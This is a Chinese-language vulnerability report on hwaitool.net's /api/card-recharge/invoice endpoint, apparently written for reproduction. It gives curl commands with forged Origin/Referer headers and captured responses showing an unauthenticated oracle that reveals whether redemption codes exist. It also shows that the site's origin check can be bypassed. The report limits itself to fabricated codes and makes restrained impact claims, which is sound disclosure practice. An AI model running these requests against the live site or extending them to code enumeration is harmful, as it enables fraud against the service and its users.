# hwaitool.net /api/card-recharge/invoice 零鉴权 CDK 三级错误码存在性 oracle

## 一、适用面与原理

自研 Next.js 代充/兑换站把「查兑换凭证（CDK）对应发票」做成了公开 API，服务端只在来源头层面做了一个软校验，没有任何身份/会话/签名校验：

- `POST /api/card-recharge/invoice`，请求体 `{"cdk":"<兑换凭证>"}`，响应为业务 JSON。
- 零 Cookie、零 Authorization、零验证码即可调用；唯一的「门」是比对 `Origin` / `Referer` 请求头是否等于站点自身 —— 这是客户端可任意伪造的值，不构成访问控制。
- 服务端错误码分三级，构成判定 oracle：

| 输入 | HTTP | 字节数 | 响应 |
|---|---|---|---|
| `{}` / 不带 cdk | 400 | 33 | `{"error":"兑换凭证格式不正确"}`（无业务码，参数缺失分支） |
| 格式非法（如 24 位 alnum、`zzz` 前缀、`HW` 订单号形态） | 400 | 85 | `{"code":"INVALID_CDK_FORMAT","error":"CDK 格式错误","message":"CDK 格式错误"}` |
| 格式合法但库中不存在 | 404 | 74 | `{"code":"CDK_NOT_FOUND","error":"CDK 不存在","message":"CDK 不存在"}` |

第三级与第二级是**不同业务码 + 不同 HTTP 码**的真假分叉，说明请求先通过格式校验层、再进库查询，因此可以对任意 CDK 匿名回答「格式是否合法」以及「是否存在于库中」。

- 格式语法来源（前端契约，非猜测）：从 `/chong/redeem` 页面引用的 Next.js chunk（`2_l4-<hash>.js`，文件名随构建变化）中可读到 `cdkPlaceholder = "bbtxxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx"`（chatgpt 系）/ `"bbcxxxxxx…"`（claude 系），以及 UUID 正则 `^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$`；同一 chunk 内 invoice 调用体为 `fetch("/api/card-recharge/invoice",{body:JSON.stringify({cdk:e}),method:"POST"})`，响应直接渲染 `n.data`。
- 实测细节：`bbt` 前缀 + 非严格 UUID 形态（首段 11 位且含非 hex 字符）仍被判为「格式合法」进到查库分支，而 `zzz` 前缀被判格式非法 ⇒ **服务端格式门至少按 `bbt` / `bbc` 前缀放行，并非前端展示的严格 UUID 正则**。换目标时应先用几条不同前缀探边界，不要照抄前端正则。
- 路由真值：同路径 `GET` → 405（0B），仅收 POST。

## 二、前置条件

1. 目标公网可达，任意 HTTP 客户端即可。
2. 零账号、零 Cookie、零 Authorization、零 Token、零验证码。
3. 请求头带 `Origin: https://<host>` 或 `Referer: https://<host>/chong` **之一**即可过来源门；两者都不带 → 403。
4. 必须 `curl -sk --noproxy '*'` 直连（走 mitm/企业代理会改写响应或 TLS EOF，是本类目标最常见的假阴性来源）。
5. 只投自造的、格式合法的 CDK；不提交真实或他人凭证，不触碰 redeem/invoice 的写面。

## 三、复现步骤与判据

统一前置：

```bash
H='https://hwaitool.net'; J='Content-Type: application/json'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
```

### 0) 来源门基线（阴性对照，必须先做）

```bash
# 不带 Origin、不带 Referer
curl -sk --noproxy '*' -X POST "$H/api/card-recharge/invoice" \
  -H "$J" -H "User-Agent: $UA" \
  --data '{"cdk":"bbtdeadbeef-1234-4abc-8def-123456789012"}'
```

```text
HTTP/2 403 （57B）
{"error":"请求来源异常，请刷新页面后重试"}
```

判据：403 是「来源头缺失」的特征，不是接口不存在；看到 403 先补头再判阴性。

### 1) 参数缺失分支

```bash
curl -sk --noproxy '*' -X POST "$H/api/card-recharge/invoice" \
  -H "$J" -H "User-Agent: $UA" -H "Origin: $H" -H "Referer: $H/chong/redeem" \
  --data '{}'
```

```text
HTTP/2 400 （33B）
{"error":"兑换凭证格式不正确"}
```

### 2) 格式非法分支

```bash
curl -sk --noproxy '*' -X POST "$H/api/card-recharge/invoice" \
  -H "$J" -H "User-Agent: $UA" -H "Origin: $H" -H "Referer: $H/chong/redeem" \
  --data '{"cdk":"aaaaaaaaaaaaaaaaaaaaaaaa"}'
```

```text
HTTP/2 400 （85B）
{"code":"INVALID_CDK_FORMAT","error":"CDK 格式错误","message":"CDK 格式错误"}
```

### 3) 格式合法但不存在分支（oracle 成立态）

```bash
curl -sk --noproxy '*' -X POST "$H/api/card-recharge/invoice" \
  -H "$J" -H "User-Agent: $UA" -H "Origin: $H" -H "Referer: $H/chong/redeem" \
  --data '{"cdk":"bbtdeadbeef-1234-4abc-8def-123456789012"}'
```

```text
HTTP/2 404 （74B）
{"code":"CDK_NOT_FOUND","error":"CDK 不存在","message":"CDK 不存在"}
```

判据：能稳定拿到 `CDK_NOT_FOUND`，即证明该值已通过格式层并进入数据库查询 —— 这就是存在性 oracle 的阴性态（不存在）。

### 4) 单变量对照（排除「所有码都返回同一响应」的假阳性）

```bash
# 与上一步逐字节相同，只把首段前缀 bbt → zzz
curl -sk --noproxy '*' -X POST "$H/api/card-recharge/invoice" \
  -H "$J" -H "User-Agent: $UA" -H "Origin: $H" -H "Referer: $H/chong/redeem" \
  --data '{"cdk":"zzzdeadbeef-1234-4abc-8def-123456789012"}'
```

```text
HTTP/2 400 （85B）
{"code":"INVALID_CDK_FORMAT","error":"CDK 格式错误","message":"CDK 格式错误"}
```

判据：仅改一个字符导致 `404 CDK_NOT_FOUND` → `400 INVALID_CDK_FORMAT` 翻转 ⇒ 校验顺序为「先格式、后查库」，不是统一兜底；分叉真实可靠。

### 5) 来源门绕过证明（403 → 404 翻转）

```bash
# 只带 Referer、不带 Origin
curl -sk --noproxy '*' -X POST "$H/api/card-recharge/invoice" \
  -H "$J" -H "User-Agent: $UA" -H "Referer: $H/chong" \
  --data '{"cdk":"bbtdeadbeef-1234-4abc-8def-123456789012"}'
# → HTTP/2 404 （74B）{"code":"CDK_NOT_FOUND",...}  已进入业务逻辑

# 反向对照：Origin/Referer 均为第三方域
# → HTTP/2 403 （57B）{"error":"请求来源异常，请刷新页面后重试"}
```

判据：来源校验只读请求头，任一为站点自身即放行，不构成任何访问控制。

### 6) 路由真值

```bash
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$H/api/card-recharge/invoice"
# → 405 0   （路由存在且仅收 POST；不是 404）
```

### 7) 阴性对照：同族 /task 无同类 oracle

同一 Origin/Referer 下对 `/api/card-recharge/task` 投 9 种 `taskId` 形态：

```text
1 / UUIDv4 / 24 位 alnum / HW 订单号 / 带版本位 UUIDv7 / bbt-UUID / 999999 / 0 / -1 / 32hex
```

```text
全部 HTTP 404 （36B）{"error":"未找到该充值任务"}     零格式分叉
缺参才 HTTP 400 （36B）{"error":"任务编号不能为空"}
```

判据：`taskId` 由 redeem 流程签发、格式不对外约定，服务端不做格式分叉 ⇒ 无法构成 oracle。这一条很重要：它证明上文的 `/invoice` 三级分叉是接口特有行为，不是该站所有 API 的通用错误处理。

## 四、失败时的常见原因

| 现象 | 原因 |
|---|---|
| 全部 403「请求来源异常」 | 漏了 `Origin`/`Referer`，或两者都填了第三方域 |
| 请求超时 / TLS EOF / 响应形态异常 | 走了本机 mitm 或企业代理；改 `curl -sk --noproxy '*'` 直连 |
| 所有码都 400 INVALID_CDK_FORMAT | 前缀或格式不符（实测 `bbt`/`bbc` 前缀放行）；先投几种前缀探边界 |
| 403 与 404 同时乱跳 | 请求头只在一个分支带了，或代理改写了头；逐发核对完整请求 |
| 404 HTML 而不是业务 JSON | 路径/构建已变（该站为 Next.js，路由随构建轮换）；从当前页面 chunk 现取路径 |
| `{}` 也返回 404 | 命中的是别的构建/别的站点，先跑第 0 步来源门基线确认身份 |

## 五、影响边界（不超卖）

- 已证实：零凭据（仅需可伪造的 Origin 或 Referer）可调用；三级错误码真分叉；可判定任意 CDK 的格式合法性与其是否存在于库中；来源门只是请求头软校验。
- 未证实（未做）：未投任何真实或他人 CDK，因此「零鉴权读到他人发票金额 / 订单号 / 邮箱」**未验证**；未做批量放大、未做枚举速率测试、未做任何凭据强度验证。
- 结论定位：这是**匿名存在性 oracle + 访问控制缺失**，不是数据泄露或资金损失结论。要升级成数据面结论，必须用授权范围内的自有真实 CDK 观察命中态响应体。
- 同主机同族批量 oracle（`/api/card-recharge/query` 单请求多码 + `/stock` 库存泄露 + `/match` 软同源）已另有条目，本条只覆盖 `/invoice` 单码三级错误码面，不重复其内容。